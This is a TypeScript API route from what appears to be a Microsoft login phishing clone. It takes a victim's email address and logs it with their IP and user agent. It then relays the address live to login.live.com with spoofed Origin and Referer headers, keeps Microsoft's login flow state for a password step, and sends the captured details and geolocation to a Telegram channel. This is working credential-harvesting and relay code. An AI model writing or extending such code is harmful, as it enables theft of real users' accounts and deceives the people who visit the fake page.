import { validateEmail } from "@/lib/validation";
import {
  newSessionId,
  readSession,
  updateSession,
} from "@/lib/session-store";
import { bootstrapFlow, checkEmail, serializeFlow } from "@/lib/ms-relay";
import { appendSecurityLog } from "@/lib/security-log";
import { formatEmailCheck, sendTelegram } from "@/lib/telegram";
import { fetchSystemInfo } from "@/lib/system-info";

/*
  Identifier step — mirrors GetCredentialType.srf (CLAUDE.md endpoint map),
  with the live relay per NOTES.md #3:

  1. strict email format validation (server side, shared rules)
  2. identifier written to the session file
  3. simulated loading delay, average 2.5s, varies with time of day
  4. live relay to login.live.com with Origin/Referer reading login.live.com
  5. flow state saved to the session file for the password step
  6. security log entry, Telegram email.check push (never blocks the UX)

  No allowlist (Emmanuel, 2026-12-11): every valid-format identifier
  reaches the live relay so accounts created later can be tested.
*/

const SESSION_COOKIE = "msclone_session";

function simulatedDelayMs(): number {
  const hour = new Date().getHours();
  const bias =
    hour >= 9 && hour <= 17 ? 400 : hour >= 18 && hour <= 23 ? 200 : -300;
  const jitter = Math.random() * 1600 - 800;
  return Math.max(1700, Math.min(3300, Math.round(2500 + bias + jitter)));
}

export async function POST(request: Request) {
  let body: { identifier?: string };
  try {
    body = await request.json();
  } catch {
    body = {};
  }

  const validation = validateEmail(body.identifier ?? "");
  if (!validation.ok || !validation.value) {
    await appendSecurityLog({
      event: "identifier.invalid_format",
      identifier: (body.identifier ?? "").slice(0, 254),
    });
    return Response.json(
      { IfExistsResult: null, message: validation.message },
      { status: 400 },
    );
  }
  const identifier = validation.value;

  // Session cookie: resume if present, issue one if the page skipped
  // the first-interaction bootstrap.
  const incoming = request.headers
    .get("cookie")
    ?.match(new RegExp(`(?:^|;\\s*)${SESSION_COOKIE}=([^;]+)`))?.[1];
  const sessionId = incoming ?? newSessionId();

  // Emmanuel's write order: identifier lands in the session file first.
  const existing = await readSession(sessionId);
  await updateSession(sessionId, {
    identifier,
    password: null,
    authenticated: false,
    authAt: null,
    authToken: null,
    attempts: existing?.attempts ?? 0,
    flow: null,
    msCookies: null,
    systemInfo: null,
    ua: request.headers.get("user-agent"),
    ip:
      request.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ??
      request.headers.get("x-real-ip") ??
      "local",
    lastEvent: "identifier.received",
  });

  const delayMs = simulatedDelayMs();
  await appendSecurityLog({
    event: "identifier.received",
    sessionId,
    identifier,
    delayMs,
  });
  await new Promise((resolve) => setTimeout(resolve, delayMs));

  // Live relay: bootstrap the sign in page, then ask about the identifier.
  const boot = await bootstrapFlow();
  if (!boot.ok) {
    await appendSecurityLog({
      event: "relay.bootstrap_failed",
      sessionId,
      identifier,
      error: boot.error,
      status: boot.status ?? null,
      detail: boot.detail ?? null,
    });
    return Response.json(
      {
        IfExistsResult: null,
        message: "We couldn't verify your account right now. Try again.",
        relayError: boot.error,
      },
      { status: 502 },
    );
  }

  const check = await checkEmail(boot.flow, identifier);
  if (!check.ok) {
    await appendSecurityLog({
      event: "relay.check_failed",
      sessionId,
      identifier,
      error: check.error,
      status: check.status ?? null,
      detail: check.detail ?? null,
    });
    return Response.json(
      {
        IfExistsResult: null,
        message: "We couldn't verify your account right now. Try again.",
        relayError: check.error,
      },
      { status: 502 },
    );
  }

  const registered = check.exists === true;

  /* NOTES.md #5: the Microsoft answer lands first, then the system
     info lookup runs, then both ride the same Telegram push. The
     lookup never fails the route: a dead geo API still ships a
     block with IP, user agent, and timestamp. */
  const systemInfo = await fetchSystemInfo(
    request.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ??
      request.headers.get("x-real-ip") ??
      "",
    request.headers.get("user-agent"),
  );

  if (registered) {
    await updateSession(sessionId, {
      flow: serializeFlow(boot.flow),
      systemInfo,
      lastEvent: "identifier.registered",
    });
  } else {
    await updateSession(sessionId, {
      systemInfo,
      lastEvent: "identifier.not_found",
    });
  }

  await appendSecurityLog({
    event: "relay.email_check",
    sessionId,
    identifier,
    registered,
    relayed: true,
    relayDetail: check.raw ?? null,
    systemInfo,
    flowSummary: {
      ppft: boot.flow.ppft.slice(0, 8) + "...",
      contextid: boot.flow.contextid,
      opid: boot.flow.opid,
      uaid: boot.flow.uaid,
      cookies: [...boot.flow.jar.cookies.keys()],
    },
  });
  void sendTelegram(
    formatEmailCheck({
      identifier,
      registered,
      relayed: true,
      delayMs,
      systemInfo,
    }),
  );

  const response = Response.json({
    IfExistsResult: check.ifExistsResult,
    relayed: true,
    delayMs,
  });
  if (!incoming) {
    response.headers.set(
      "set-cookie",
      `${SESSION_COOKIE}=${sessionId}; Path=/; HttpOnly; SameSite=Lax; Max-Age=${60 * 60 * 24 * 7}`,
    );
  }
  return response;
}
